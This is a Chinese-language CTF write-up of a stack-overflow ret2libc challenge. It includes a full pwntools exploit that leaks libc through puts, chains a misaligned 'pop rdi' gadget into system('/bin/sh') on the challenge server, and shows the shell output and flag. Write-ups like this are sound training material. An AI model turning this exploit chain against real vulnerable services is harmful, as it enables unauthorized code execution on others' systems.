---
title: bjdctf_2020_babyrop 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2libc
  - ROP
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 11:30:00
---


# bjdctf_2020_babyrop 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | BJDCTF 2020（babyrop） |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | 2.23-0ubuntu11（Ubuntu 16.04） |
| 远端 | `a832d896bf4fb287f98e8286.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

`vuln()` 只有一个 `read`：

```c
ssize_t vuln()
{
  char buf[32]; // [rsp+0h] [rbp-20h]

  puts("Pull up your sword and tell me u story!");
  return read(0, buf, 0x64u);
}
```

`buf` 位于 `rbp-0x20`，到返回地址偏移 **0x28**，可读入 `0x64` 字节，足够覆盖返回地址。`main` 里只调用一次 `vuln()`，所以 ROP 末尾要返回 `main` 才能打第二轮。

## 0x02 利用思路

程序本身没有 `pop rdi; ret`，但 `__libc_csu_init` 尾部有这个序列：

```asm
400732: 41 5f        pop r15     ; 0x41 是 REX 前缀
400734: c3           ret
```

从 **0x400733** 进入时，`0x41` 被当作 `pop rdi` 的 REX 前缀吃掉，`0x5f` 正好是 `pop rdi`，`0xc3` 是 `ret`——得到一个错位出来的 `pop rdi; ret`。

两轮利用：

1. `pop rdi` → `puts@got` → `puts@plt` → `main`，泄露 libc 后回主函数重新读一次输入。
2. 泄露的 `puts` 低 12 位是 `0x690`，对应 Ubuntu 16.04 的 **2.23-0ubuntu11**：`puts` 偏移 `0x6f690`，`system` 偏移 `0x45390`，`/bin/sh` 偏移 `0x18cd57`。
3. 第二轮 `ret` → `pop rdi` → `/bin/sh` → `system`，多垫一个 `ret` 保证 16 字节对齐。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='amd64', os='linux', log_level='info')
e = ELF('./pwn')

# 远程 puts 低 12 位是 0x690 → libc6 2.23-0ubuntu11（Ubuntu 16.04）
PUTS_OFF = 0x6f690
SYSTEM_OFF = 0x45390
BINSH_OFF = 0x18cd57

io = remote('a832d896bf4fb287f98e8286.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='a832d896bf4fb287f98e8286.tcp-ctf2.dasctf.com')

POP_RDI = 0x400733        # csu 里错位得到的 pop rdi; ret
RET = 0x4004c9
OFF = 0x28

# ---------- 第一轮：泄露 puts，回 main ----------
io.recvuntil(b'Pull up your sword and tell me u story!\n')
io.sendline(b'A' * OFF + p64(POP_RDI) + p64(e.got['puts'])
            + p64(e.plt['puts']) + p64(e.symbols['main']))

puts_leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = puts_leak - PUTS_OFF
assert libc_base & 0xfff == 0

# ---------- 第二轮：system("/bin/sh") ----------
io.recvuntil(b'Pull up your sword and tell me u story!\n')
io.sendline(b'A' * OFF + p64(RET) + p64(POP_RDI) + p64(libc_base + BINSH_OFF)
            + p64(libc_base + SYSTEM_OFF))

io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{eeeb855e-cb2c-472e-8ba7-a0bcee3450d2}
```

## 0x05 小结

- 没有现成 `pop rdi` 时，`__libc_csu_init` 的 `pop r15; ret` 错一位就是 `pop rdi; ret`，这是不用 ret2csu 也能拿到的便宜 gadget。
- `vuln()` 只被调用一次，ROP 必须回 `main` 才能有第二发。
